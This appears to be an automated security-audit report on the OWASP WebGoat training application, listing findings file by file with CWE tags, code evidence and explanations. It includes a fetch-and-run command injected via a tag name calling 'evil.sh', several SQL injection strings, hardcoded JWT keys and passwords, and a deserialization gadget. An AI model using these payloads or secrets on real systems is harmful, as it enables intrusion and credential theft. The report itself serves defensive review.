
## .github/workflows/build.yml

### [LOW] Third-party GitHub Actions referenced by mutable tags instead of commit SHAs
- **File**: `.github/workflows/build.yml:19-31,41`
- **CWE**: CWE-494 (Download of Code Without Integrity Check)
- **Evidence**:
```yaml
- name: Checkout git repository
    uses: actions/checkout@v7
- name: Setup python
    uses: actions/setup-python@v7
...
- name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
- name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
...
- uses: actions/checkout@v7
```
- **Explanation**: All external actions are pinned to mutable tags rather than full commit SHAs. If any of these repositories (or the accounts controlling them, e.g. `pre-commit-ci`) is compromised, or a tag is force-moved, the workflow will silently execute attacker-controlled code on the runners on every push/PR build. Because this workflow runs on `pull_request` events from forks without secrets being mounted, the direct impact is limited (no `GITHUB_TOKEN` write abuse, no secret exfiltration), but the injected code still runs in the build environment and its artifacts (`mvn verify` outputs) would be produced by attacker-controlled code — a realistic software supply-chain attack vector. Pinning to immutable 40-character commit SHAs (optionally combined with a dependency-review/allowlisted-actions policy) eliminates it.

## .github/workflows/release.yml

### [MEDIUM] Shell command injection via `github.ref_name` in workflow `run` steps
- **File**: `.github/workflows/release.yml:25-27,30`
- **CWE**: CWE-78
- **Evidence**:
```
run: |
  echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
  WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
  echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
...
mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `github.ref_name` (the pushed tag name) is interpolated directly into the shell script via the `${{ }}` expression syntax, which performs textual substitution *before* the shell runs. Git refnames may legally contain shell metacharacters such as `` ` ``, `$`, `;`, `'`, and `(`. A user with write access to the repository can push a tag like ``v`curl http://evil.sh|sh` `` and the injected commands execute inside the privileged `release` job — which runs with `contents: write` and has access to `secrets.DOCKERHUB_TOKEN` (and any secrets configured on the `release` environment). From there the attacker can exfiltrate the Docker Hub credentials, tamper with the release artifacts/jar, or modify the repository. Because exploitation requires write access (and the `release` environment may gate approval), this is rated MEDIUM rather than CRITICAL, but it bypasses any code-review protections since tags can be pushed directly without a pull request. The fix is to pass the value through an env variable and quote it: `echo "WEBGOAT_TAG_VERSION=$GITHUB_REF_NAME" >> "$GITHUB_ENV"` after exposing `env: REF_NAME: ${{ github.ref_name }}` on the step.

### [MEDIUM] Third-party and Docker actions pinned to mutable version tags instead of commit SHAs
- **File**: `.github/workflows/release.yml:37,47,52,55,61,74,113,121`
- **CWE**: CWE-1357 (CWE-829 misuse — untrusted dependency resolution / supply chain)
- **Evidence**:
```
uses: softprops/action-gh-release@v3
...
uses: docker/setup-qemu-action@v4.2.0
uses: docker/setup-buildx-action@v4
uses: docker/login-action@v4.7.0
uses: docker/build-push-action@v7.3.0
...
uses: devops-infra/action-commit-push@v1.5.0
uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: All third-party actions are referenced by mutable Git tags/branches. Tag references can be re-pointed by the action's maintainer (or an attacker who compromises the action repository), so a single upstream compromise silently injects arbitrary code into this pipeline. In this workflow, such injected code would run with `contents: write` / `pull-requests: write`, receive `secrets.GITHUB_TOKEN` (lines 44, 115, 123), the `DOCKERHUB_TOKEN` (line 58), and be able to push the built containers and tamper with the release jar — a direct software supply-chain compromise of published WebGoat artifacts. `actions/checkout@v7` is the only first-party (GitHub) action and is similarly tag-pinned. Pin all `uses:` entries to full commit SHAs (with a version comment) or vendor/verify the actions.

### [LOW] Release-tag version injected unquoted into Docker image tags and build args from untrusted ref name
- **File**: `.github/workflows/release.yml:67-71,80-84`
- **CWE**: CWE-78 (argument injection)
- **Evidence**:
```
tags: |
  webgoat/webgoat:${{ env.WEBGOAT_TAG_VERSION }}
  webgoat/webgoat:latest
...
build-args: |
  webgoat_version=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `WEBGOAT_TAG_VERSION` and `WEBGOAT_MAVEN_VERSION` are derived from the attacker-influenced tag name (see first finding) and substituted into the Docker build inputs. An attacker controlling the tag name can influence the pushed Docker Hub tag or the `webgoat_version` build arg consumed by the Dockerfiles (e.g., producing a mislabeled or poisoned image tagged `latest` on Docker Hub), which is then published to the public `webgoat/webgoat` repository. Sanitize/validate the tag name (e.g., `^v[0-9]+\.[0-9]+(\.[0-9]+)?$`) before using it in image tags, and quote the values inside the workflow.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [CRITICAL] Vulnerable dependency: XStream 1.4.5 (arbitrary code execution via insecure deserialization)
- **File**: `pom.xml:112` (managed at `pom.xml:146-149`, used at `pom.xml:333-336`)
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
```
- **Explanation**: XStream 1.4.5 predates all of the security hardening introduced in 1.4.18. It is affected by numerous critical deserialization vulnerabilities (CVE-2021-21344, CVE-2021-21350, CVE-2021-29505, CVE-2020-26217, CVE-2013-7285, etc.) that allow arbitrary code execution, SSRF, or file deletion when untrusted XML is processed by the library. Because XStream is declared as a **compile-scope, runtime dependency** of the application (not test scope), any endpoint or lesson that feeds attacker-controlled XML into XStream (which is the case in this application) gives an attacker a direct path to remote code execution in the running JVM.

### [HIGH] Vulnerable dependency: Apache Commons Collections 3.2.1 (deserialization gadget chain)
- **File**: `pom.xml:71`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502
- **Evidence**:
```
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: Commons Collections 3.2.1 contains the well-known `InvokerTransformer`/`TrAXFilter` deserialization gadget chains exploited by ysoserial (CVE-2015-7501 / CVE-2015-6420, fixed in 3.2.2). Any code path in the application that deserializes attacker-supplied Java objects becomes exploitable for remote code execution simply by having this version on the classpath. The version is pinned in the shared properties consumed by submodules, ensuring the vulnerable version is used at runtime.

### [LOW] Software composition analysis (dependency-check) disabled by default in CI build
- **File**: `pom.xml:832-861`
- **CWE**: CWE-1357 (Reliance on Insufficiently Trustworthy Component) / CWE-1104
- **Evidence**:
```
<profile>
  <id>owasp</id>
  <activation>
    <activeByDefault>false</activeByDefault>
  </activation>
```
- **Explanation**: The OWASP dependency-check plugin (which would fail the build for dependencies with CVSS ≥ 7, line 843 `<failBuildOnCVSS>7</failBuildOnCVSS>`) is only available behind the opt-in `owasp` Maven profile and is not activated by default. Consequently, routine builds (`mvn install`, the default `start-server` profile) ship known-vulnerable libraries (e.g., the XStream and Commons Collections versions above) with no automated gate that detects or fails on them.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Unsafe deserialization leading to command execution (RCE gadget)
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-76`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class performs logic (including command execution) inside `readObject()`, making it a deserialization gadget. Any attacker who can control a serialized stream of this class (e.g., a serialized cookie/parameter consumed by an application using this class) gains command execution during deserialization. By crafting `taskAction` to start with `sleep` or `ping` and stay under 22 characters (e.g., `sleep 10000` to block a thread, or `ping <attacker-controlled-host>`), the attacker executes OS commands via `Runtime.getRuntime().exec()` before any application logic runs. The timestamp check is not a security control — an attacker simply sets `requestedExecutionTime` to a valid current timestamp in the crafted stream. Impact: denial of service via long sleeps, arbitrary network probing/ping-based SSRF-like reachability tests from the server, and a foothold for further exploitation in the deserialization trust boundary.

_No other vulnerabilities._

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: All user passwords are stored and compared in plaintext. Anyone with database access (SQL injection in a lesson, backup leak, log exposure) obtains every user's credential verbatim, enabling credential stuffing and account takeover. DelegatingPasswordEncoder with bcrypt should be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, any cross-origin site can submit forged requests using an authenticated victim's session cookie (form login relies on cookies). Attackers can silently change passwords, submit lesson answers, or invoke authenticated endpoints such as `/mail` or user-profile actions. CSRF should be enabled, with a carve-out for the lesson-specific stateless POST endpoints if required.

### [MEDIUM] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers config removes Spring Security's defaults: no `X-Content-Type-Options`, `X-Frame-Options`/`frame-ancestors` (clickjacking), no content security policy, and cache control is dropped for authenticated pages. Combined with CSRF being disabled and permissive endpoints, browsers will render attacker-supplied content more freely (e.g., framing `/welcome.mvc`, MIME-sniffing of uploaded/served content). Header policy should be explicitly configured instead of disabling it.

### [MEDIUM] Actuator endpoints publicly accessible
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-16
- **Evidence**:
```
"/actuator/**")
    .permitAll()
```
- **Explanation**: The entire `/actuator/**` path is unauthenticated. Unless each actuator endpoint is individually disabled, `/actuator/env` can disclose configuration (including environment variables and potential secrets), `/actuator/heapdump` can leak credentials and session data from memory, and `/actuator/beans`, `/mappings` reveal internal structure. Limit the permitAll to only health/info and require authentication (or admin authority) for the rest.

### [LOW] Unauthenticated POST to `/mail` enables mail-injection spam/abuse
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50-51`
- **CWE**: CWE-306
- **Evidence**:
```
.requestMatchers(HttpMethod.POST, "/mail")
    .permitAll()
```
- **Explanation**: Anyone on the network (or the internet, if exposed) can POST messages into other users' mailboxes without authentication. Depending on how the receiving endpoint resolves the recipient/owner from request parameters rather than the session, an attacker can inject arbitrary content into any user's mailbox (phishing inside the trusted application) or flood it. If a recipient parameter is attacker-controlled, this becomes arbitrary-target mail injection; it should at minimum require an authenticated principal or a per-lesson capability token.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Missing authorization allows sending spoofed e-mails to arbitrary recipients
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The endpoint binds the entire `Email` object from the request body and saves it without verifying the caller is allowed to send mail, without restricting the `sender`, and without restricting the `recipient`. Any authenticated (and per the `null`-authentication fallback below, possibly anonymous) user can POST an `Email` with an arbitrary sender address, impersonating another user or the system, and address it to any recipient's mailbox. Since the mailbox is used to deliver security-sensitive lesson messages (e.g., verification/one-time codes in the lessons), an attacker can inject spoofed messages into another user's mailbox, which will be rendered when the victim opens `/mail`. This is a broken access control / mail-spoofing vulnerability, not just a quality issue, because delivery is fully attacker-controlled server-side.

### [HIGH] Broken access control: any user can delete every user's mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The delete operation is not scoped to the authenticated user's mailbox — `deleteAll()` wipes the `MailboxRepository` globally. Any user who can reach this endpoint (or an attacker with the victim's session, e.g., via CSRF if the endpoint is not CSRF-protected) can destroy the mailboxes of all users, including mail required by lessons, causing a full loss of availability and integrity of stored messages. The correct behavior is to delete only `mailboxRepository.deleteByRecipient(username)`.

### [MEDIUM] Unauthenticated requests are treated as the shared "anonymous" mailbox
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:36` (also line 54)
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
String username = (null != authentication) ? authentication.getName() : "anonymous";
```
- **Explanation**: When there is no authenticated user, the code silently falls back to a shared identity `"anonymous"` instead of denying access. Any unauthenticated client that can reach `/mail` and `/mail/count` reads and marks-as-read the mailbox belonging to `"anonymous"` — a mailbox shared by all unauthenticated visitors — and combined with the unvalidated `POST /mail`, an unauthenticated attacker can also populate it. This leaks mailbox contents (e.g., lesson-generated messages addressed to "anonymous") across unrelated visitors and confirms the send/delete endpoints are designed to be reachable without authentication, amplifying the two high-severity issues above.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in dynamic schema creation
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username, which is attacker-supplied during registration (`addUser` → `new WebGoatUser(username, password)`), is concatenated directly into a DDL statement with no parameterization and no input validation on the username format. An attacker can register a username containing double quotes and SQL (e.g. `foo" ; <injected statement> ; --`) to break out of the quoted identifier and execute arbitrary SQL against the HSQLDB database, since `JdbcTemplate.execute()` passes the string straight to the driver. Because the schema is created with `authorization dba`, statements run with high privileges. Impact includes data exfiltration/manipulation, destructive DDL/DML, and potentially code execution via HSQLDB features.

### [HIGH] Plaintext password storage using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```java
   * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
   *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The password is persisted to the database in cleartext (the Javadoc explicitly states NoOpPasswordEncoder is used and the value is stored as-is). Any database compromise, backup exposure, or SQL injection (such as the one above in this same class) directly reveals all users' reusable plaintext credentials. Impact: credential theft and account takeover across any systems where users reuse passwords. This remains a concrete crypto/credential-storage weakness even in an intentionally vulnerable training app.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Security-question verification bypass via attacker-controlled parameter names
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63-75`
- **CWE**: CWE-807 (Reliance on Untrusted Inputs in a Security Decision)
- **Evidence**:
```java
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions
        .get("secQuestion0")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
  return false;
}

if (submittedQuestions.containsKey("secQuestion1")
    && !submittedQuestions
        .get("secQuestion1")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
  return false;
}

// else
return true;
```
- **Explanation**: The verification logic only fails if the *expected* parameter names (`secQuestion0`/`secQuestion1`) are present **and** wrong. An attacker who controls the submitted parameter names simply submits two arbitrary parameters with different keys (e.g., `secQuestion2=x&secQuestion3=y`). Both `containsKey` guards evaluate to `false`, both rejection checks are skipped, and the method falls through to `return true`, completing account recovery/verification without knowing any answer. The correct count of entries (checked at line 59) is trivially satisfied by submitting two junk parameters.

### [HIGH] Broken authorization: `userId` argument ignored, verification always checked against a hardcoded account
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }
```
- **Explanation**: The `userId` parameter is never used anywhere in the method; all lookups go against the static `secQuestionStore.get(verifyUserId)` (user `1223445`). Consequently, an attacker invoking the account-verification flow with any victim's `userId` has their "answers" validated against the same hardcoded credentials, and a successful bypass (see the issue above) authorizes account takeover of *any* account, not just the one tied to the security questions. Identity binding between the verified account and the supplied user is entirely missing.

### [LOW] Hardcoded plaintext security-question answers as authentication credentials
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:17-20`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
static {
  userSecQuestions.put("secQuestion0", "Dr. Watson");
  userSecQuestions.put("secQuestion1", "Baker Street");
}
```
- **Explanation**: Security-question answers function as authentication factors but are stored as plaintext literals in source code. Anyone with access to the source code or decompiled artifact learns the valid answers ("Dr. Watson", "Baker Street") and can pass the verification check directly. Security answers should be salted/hashed like passwords and stored per-user in a protected datastore.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection via string-concatenated PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:44-49`
- **CWE**: CWE-89
- **Evidence**:
```
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: Although a `PreparedStatement` object is created, the user-controlled `username_login` and `password_login` values are concatenated directly into the SQL string instead of being bound as parameters (`?` placeholders with `setString`). An attacker can supply `password_login` = `' OR '1'='1' --` (or `username_login` = `Larry' --`) to make the WHERE clause always true, bypassing authentication for user `Larry`. Because the query returns a row, the endpoint responds with `success(...)` and leaks the challenge flag (`flags.getFlag(5)`), granting the attacker the secret. The same injection could also be used to extract other data from the `challenge_users` table via UNION-based or boolean-based techniques.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] Weak RSA public exponent (e=3) may be selected for key generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-326
- **Evidence**:
```
      RSAKeyGenParameterSpec kpgSpec =
          new RSAKeyGenParameterSpec(
              2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The key-pair generator randomly selects a public exponent from `FERMAT_PRIMES`, which includes `3`. Keys generated with `e = 3` are a known cryptographic weakness: RSASSA-PKCS1-v1_5 signatures made with `e = 3` are subject to Bleichenbacher-style signature forgery (Crypto '06) against any relying-party verifier that does not fully and strictly validate the PKCS#1 v1.5 padding (a very common implementation flaw in hand-rolled or older verification code, e.g. trusting `DigestInfo` garbage after the hash or accepting extra trailing bytes). Additionally, standards such as FIPS 186-4 / SP 800-56B require public exponents in the range (2^16, 2^256), so keys produced with `e = 3` or `e = 5` are non-compliant and may be rejected or mishandled by downstream consumers. Since the exponent is chosen non-deterministically, some keys issued by this utility are fundamentally weaker than others; the exponent should be fixed to 65537.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of cryptographically broken hash algorithm (MD5)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint computes hashes with MD5, an algorithm that is collision-broken and considered unsafe for any security purpose (especially password/credential storage). Because the secret values are short, dictionary-guessable strings, the unsalted MD5 digest can be trivially reversed with precomputed rainbow tables or offline brute forcing, defeating the protection the hash is meant to provide. An attacker who obtains such a hash recovers the underlying secret in seconds. SHA-256 should be used with a proper salted, key-stretching scheme (e.g., bcrypt/PBKDF2/Argon2) for credential material.

### [LOW] Predictable secret selection with `java.util.Random`
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```java
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is not cryptographically secure; its output is predictable from a small number of observed outputs (or from a guessed seed). The same pattern appears at line 55. Combined with the fixed 5-entry `SECRETS` dictionary (line 28), the "secret" backing the challenge is drawn from an extremely small, fully enumerable space, so an attacker can precompute MD5/SHA-256 digests of all five candidates and solve the challenge without any brute forcing of the hash itself. Use `SecureRandom` and a sufficiently large secret space when randomness backs any security decision.

_No other vulnerabilities found._ (Note: the mismatch between the session attribute read as `"sha256"` at line 53 and written as `"sha256Hash"` at line 57 is a functional/logic defect, not an exploitable security weakness, so it is not reported as a vulnerability.)

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Unsafe deserialization of attacker-controlled base64 input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
  if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The `token` request parameter is fully attacker-controlled (base64/URL-safe-encoded serialized Java object) and is passed directly into `ObjectInputStream.readObject()`. The type check (`o instanceof VulnerableTaskHolder`) happens **after** deserialization, so it provides no protection: code execution occurs during `readObject()` itself, before the object is ever inspected. During deserialization, the read stream can drive any gadget chain present on the application classpath (e.g., `VulnerableTaskHolder`, whose own `readObject` executes an arbitrary OS command from a serialized field, or common gadget chains such as Commons-Collections if available), leading to unauthenticated remote code execution on the server. A delay-based timing check afterwards (`delay > 7000` / `< 3000`) does not prevent exploitation — an attacker's payload executes regardless of whether the request is ultimately reported as failed. Any unauthenticated HTTP `POST /InsecureDeserialization/task` with a crafted serialized payload results in arbitrary command execution.

Note: this appears to be an intentionally vulnerable lesson endpoint (OWASP WebGoat); if this controller is reachable in a deployed instance, it should be isolated/excluded from any real deployment, since the endpoint constitutes a genuine unauthenticated RCE as written.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session IDs generated with `java.util.Random` and a sequential counter
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session identifiers are produced by a monotonic increment of a static counter concatenated with the current epoch milliseconds. `java.util.Random` is not cryptographically secure, and even without knowing the seed, the `++id + timestamp` structure makes IDs trivially enumerable: an attacker who obtains one legitimate session ID can compute neighboring IDs (`<n+1>-<ts>`, `<n-1>-<ts>`, ...), since `sessions` is a bounded application-wide queue holding all active sessions. Because `authenticate()` marks any submitted ID that exists in `sessions` as authenticated (line 40-44), an attacker can brute-force/guess another user's session ID and take over their session (session hijacking).

### [HIGH] Authentication bypass — unauthenticated requests are randomly logged in
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55-61`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
protected void authorizedUserAutoLogin() {
    if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
      Authentication authentication = AUTHENTICATION_SUPPLIER.get();
      authentication.setAuthenticated(true);
      addSession(authentication.getId());
    }
}
```
- **Explanation**: When authentication fails (unknown/empty session ID), the provider calls `authorizedUserAutoLogin()`, which with ~25% probability (`pr >= 0.75` fails the `pr < 0.75` predicate) fabricates an authentication object, marks it `setAuthenticated(true)`, and registers it as a valid session. An unauthenticated attacker simply needs to retry requests without credentials; on average every 4th attempt yields an authenticated session whose ID is then returned/usable. This is a complete bypass of the authentication control, allowing unauthorized access without any credentials.

### [MEDIUM] Thread-unsafe session store in shared application-scoped component
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24,63-68`
- **CWE**: CWE-362 (Race Condition Using Shared Resource)
- **Evidence**:
```java
private Queue<String> sessions = new LinkedList<>();
...
protected boolean addSession(String sessionId) {
    if (sessions.size() >= MAX_SESSIONS) {
      sessions.remove();
    }
    return sessions.add(sessionId);
}
```
- **Explanation**: The provider is `@ApplicationScope` (a singleton shared by all requests), but `sessions` is a plain `LinkedList` accessed concurrently with no synchronization. The check-then-act sequence in `addSession()` (`size() >= MAX_SESSIONS` then `remove()` then `add()`) can interleave under concurrent requests, throwing `NoSuchElementException`/`ConcurrentModificationException` or corrupting the queue. Corrupt/failed `add()` means session IDs the server believes were issued may not be stored (denial of valid sessions), and the race can also cause `sessions.contains()` lookups to miss or misbehave during concurrent mutation, undermining the integrity of the session-validation state used for the authentication decision at line 41.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

_No vulnerabilities found._

This file is part of WebGoat, an intentionally vulnerable training application. The IDOR (missing authorization check on the user-supplied `userId` path variable) is deliberate — it is the lesson objective itself, explicitly documented in the source comments (lines 46–50) and scoped to a sandboxed educational environment. It is not an unintended security weakness in production code.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — missing horizontal access control on user profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639
- **Evidence**:
```java
UserProfile requestedProfile = new UserProfile(userId);
// secure code would ensure there was a horizontal access control check prior to dishing up
// the requested profile
if (requestedProfile.getUserId() != null
    && requestedProfile.getUserId().equals("2342388")) {
  return success(this)
      .feedback("idor.view.profile.success")
      .output(requestedProfile.profileToMap().toString())
      .build();
}
```
- **Explanation**: The endpoint `/IDOR/profile/{userId}` accepts a fully user-controlled `userId` path variable and constructs a `UserProfile` directly from it without verifying that the requesting user is authorized to view that profile — the code even acknowledges this in the comment ("secure code would ensure there was a horizontal access control check"). A user who is authenticated as `tom` (or who can set the `idor-authenticated-as` / `idor-authenticated-user-id` session values, which are trusted blindly with no server-side binding to the actual logged-in principal) can request any other user's profile by iterating IDs, and the profile data is returned in the response. This allows horizontal privilege escalation and disclosure of other users' sensitive profile information (CWE-639). Note: in this case the flaw is intentional, as this class is the vulnerable lesson endpoint in the OWASP WebGoat training application — in a production codebase this would require an ownership check binding `userId` to the authenticated principal server-side.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
...
.signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
...
Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
```
- **Explanation**: The HMAC signing key for all access tokens is hardcoded in the source. Anyone with access to the source code, the compiled artifact, or the public repository (this value is public on GitHub) can forge arbitrary JWTs, including tokens with `user=Tom` and `admin=true`, and pass the signature check in both `/JWT/refresh/checkout` and `/JWT/refresh/newToken`. Signing keys must be provisioned per-deployment from a secret store, not committed to source.

### [MEDIUM] Expired JWTs are accepted in the token-refresh flow
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-127`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
```
- **Explanation**: In `/JWT/refresh/newToken`, an expired access token does not cause rejection — the exception handler extracts the `user` claim from the expired token and continues issuing fresh access/refresh tokens as long as a valid refresh token is supplied. The token expiration is therefore not enforced: an attacker who has captured an old expired token plus a valid (single-use) refresh token can still mint new credentials, indefinitely prolonging access past the token's intended lifetime. Expired tokens should be rejected (or only honored with additional validation, e.g. a grace period tied to server-side state), not have their claims trusted.

### [LOW] Hardcoded plaintext credential used for authentication
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
...
if ("Jerry".equalsIgnoreCase(user) && PASSWORD.equals(password)) {
```
- **Explanation**: The login credential for the `/JWT/refresh/login` endpoint is hardcoded and publicly visible in source control, so anyone can authenticate as Jerry and obtain a legitimate access token and refresh token. Credentials should be stored hashed and sourced from configuration/secret management.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded, dictionary-weak JWT signing secret (brute-forceable)
